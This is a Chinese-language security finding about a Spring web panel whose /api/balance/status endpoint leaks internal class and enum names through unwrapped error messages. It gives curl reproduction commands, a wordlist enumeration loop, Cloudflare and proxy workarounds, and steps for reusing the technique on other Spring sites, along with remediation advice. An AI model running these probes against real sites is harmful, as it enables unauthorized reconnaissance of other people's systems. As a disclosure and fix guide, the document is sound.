# Tools Share 面板 GET /api/balance/status：wallet 参数枚举反序列化失败回显内部类全限定名（Java enum oracle）

## 结论

Java Spring 面板子域 `dash.<主域>` 的 `GET /api/balance/status` 把 query 参数 `wallet` 直接绑定到
`generator.db.ext.WalletEnum`。转换失败时**没有统一异常包装**，Spring 原始异常 message 以 `{"c":500,...}` 直出：

| 输入 | 回显 | 泄露内容 |
|---|---|---|
| 不带 `wallet` 参数 | `{"c":500,"msg":"Parameter specified as non-null is null: method com.seo.mitm.controller.BalanceController.status, parameter wallet"}` | Controller 全限定名 + 方法名 + 参数名 |
| `wallet=admin`（任意非法值） | `{"c":500,"msg":"No enum constant generator.db.ext.WalletEnum.admin"}` | 枚举类全限定名 + 输入原样回显 |
| `wallet=Main`（合法常量） | `HTTP 200 {"c":0,"data":{"username":"","remain":0,"freezeRemain":0,"lastBalanceId":0}}` | 正常业务分支 |

因此它是一个**稳定的「枚举常量存在性」oracle**：合法常量走正常分支，非法常量必报 `No enum constant`。
只需普通用户登录态（注册零验证），无需任何后台权限。

## 前置条件

1. **一个普通用户会话**：
   `POST /api/account/register?ts=<13 位毫秒>`，body `{"username","password","email"}`——
   无验证码、无邮箱验证、无邀请码。响应 `Set-Cookie` 下发 `GMITM_token=<JWT>|<b64>`。
   **`|` 后的 b64 后缀必须原样保留**，截断或丢掉即 401。
2. 全程 `curl --noproxy '*'` 直连：走本机/平台代理对该族目标会 502 或 TLS 异常（假阴性）。
3. 带 `-k` 与桌面浏览器 UA：Cloudflare 边缘对无 UA 裸请求会 challenge，返回 HTML 而非 JSON。
4. 后端为 Java Spring（包名可从无参请求的异常体直接取得）。

## 复现（四发定论）

```bash
H=https://dash.<主域>; UA='<桌面 Chrome UA>'; CK='GMITM_token=<JWT>|<b64>'

# ① 缺参：泄露 Controller 全限定名 + 方法名 + 参数名
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" "$H/api/balance/status"
# {"c":500,"msg":"Parameter specified as non-null is null: method com.seo.mitm.controller.BalanceController.status, parameter wallet"}

# ② 非法枚举值：泄露枚举类全限定名
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" --get --data-urlencode 'wallet=admin' "$H/api/balance/status"
# {"c":500,"msg":"No enum constant generator.db.ext.WalletEnum.admin"}

# ③ 阳性对照：已知合法常量走正常业务分支
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" --get --data-urlencode 'wallet=Main' "$H/api/balance/status"
# HTTP 200 {"c":0,"data":{"username":"","remain":0,"freezeRemain":0,"lastBalanceId":0}}
curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" --get --data-urlencode 'wallet=Invite' "$H/api/balance/status"
# HTTP 200 同形

# ④ 权限门槛：不带 Cookie → 401，证明需登录态而非全匿名
curl -sk --noproxy '*' -A "$UA" "$H/api/balance/status"
# {"c":401,"msg":"Token 无效或过期 请重新登录 code 1"}
```

## 判据

- **枚举常量不存在**：body 含 `No enum constant <包名>.<枚举类>.<输入>`。
- **枚举常量存在**：不再出现 `No enum constant`，而是正常业务响应（`c:0` + `data`）或该分支自己的业务错误。
- **必须做阳性对照**：至少要有一个已知合法值（本例 `Main` / `Invite`）返回 `c:0`，
  否则无法排除「整个端点对所有输入都报同一个 500」这种退化情况。
- **必须做权限负对照**：不带 Cookie 应 401；若匿名也能读到异常体，则是更严重的另一类问题（见文末关联条目）。
- 读 **body 的 `c` 字段**，不要只看 HTTP 状态码：该后端把业务错误也包在 200/500 混合里。

## 字典枚举用法

```bash
while read w; do
  printf '%-16s ' "$w"
  curl -sk --noproxy '*' -A "$UA" -H "Cookie: $CK" \
       --get --data-urlencode "wallet=$w" "$H/api/balance/status" | head -c 200; echo
  sleep 1
done < words.txt
```

命中「不再报 `No enum constant`」即该常量存在，随后可针对该分支继续探测（不同 wallet 分支返回的字段不同，
可反推业务模型）。串行 ≥1s，别并发。

**枚举名从哪里来**：先由缺参错误拿到 Controller + 参数名，再从前端 bundle 里 grep 枚举定义
（本例 `chunk-ZWC3BQF2.js` 中 `IF` 枚举仅 `{Main, Invite}`，`balanceService.status(i)` 固定传 `IF.Main`，
与实测合法值完全吻合——这也说明该错误路径是 Spring 参数绑定的正常失败分支，不是人为植入的后门）。

## 通用化：同类 Spring 站上的复用方式

任何把 query/body 参数绑定到 Java enum 的接口，只要**没有统一异常包装**，都会出现同一形态：

1. 传一个必然非法的值 → `No enum constant <FQCN>.<value>`：泄露包名 + 枚举类名。
2. 不传参数 → `Parameter specified as non-null is null: method <FQCN>.<method>, parameter <name>`：
   泄露控制器全限定名 + 方法签名 + 参数名。
3. 两者结合即可测绘内部包结构与调用面，再拿枚举类名去猜兄弟 Controller / 兄弟 Enum。

这是**低危但高复用价值**的入口：不直接泄露凭据或业务数据，但能把后续路径枚举从盲猜变成有结构可依。

## 失败时的常见原因

1. **走了代理**：502 / TLS 异常 → 加 `--noproxy '*'`（本条全程直连）。
2. **不带 UA 或 `-k`**：Cloudflare 边缘直接 challenge，返回 HTML 挑战页而不是 JSON —— 会被误判成"不存在"。
3. **Cookie 被截断**：`GMITM_token` 形如 `<JWT>|<b64>`，在 `|` 处或第一个 `.` 处截断都直接 401；
   用 `-c cj.txt` 存整个 Set-Cookie 再 `-b cj.txt` 最稳。
4. **只看状态码**：业务错误与参数绑定错误都混在 HTTP 200/500 之间，必须读 body 的 `c` / `msg`。
5. **没有阳性对照**：若跳过 `wallet=Main`，无法证明 oracle 能区分存在与不存在，结论站不住。
6. **站点已修补**：加了统一异常处理器后只返回通用 400 且无 message，oracle 失效 —— 此时改用同站其它 `/api/*` 端点重新探。
7. **该用户 wallet 未初始化**：合法值返回的 `data` 可能是全 0 / 空 username，这不代表常量非法，判据只看有无 `No enum constant`。

## 影响与定界

泄露的是内部包名/类名/枚举类名（`generator.db.ext.*`、`com.seo.mitm.controller.*`），
不直接泄露凭据、token 或业务数据，按 **low** 记。

真实价值在于**系统性**：该后端不止一处把 query 参数直接反序列化为 Java enum、失败即回显全限定类名。
同站 `GET /api/config/kv`（零鉴权 + `ConfigTypeEnum`）是同一缺陷的另一个实例，两者共同证明这不是单点疏漏，
而是一处可批量复用的代码结构探测面。

## 修复口径

- 统一异常包装：`MethodArgumentTypeMismatchException` / `ConversionFailedException` 一律返回固定 400 文案，
  不把异常 message 直出给调用方。
- 枚举参数用显式白名单校验，未知值返回统一错误码。
- 生产环境关闭 `spring.mvc.throw-exception-if-no-handler-found` 之外的详细错误输出与 `server.error.include-message`。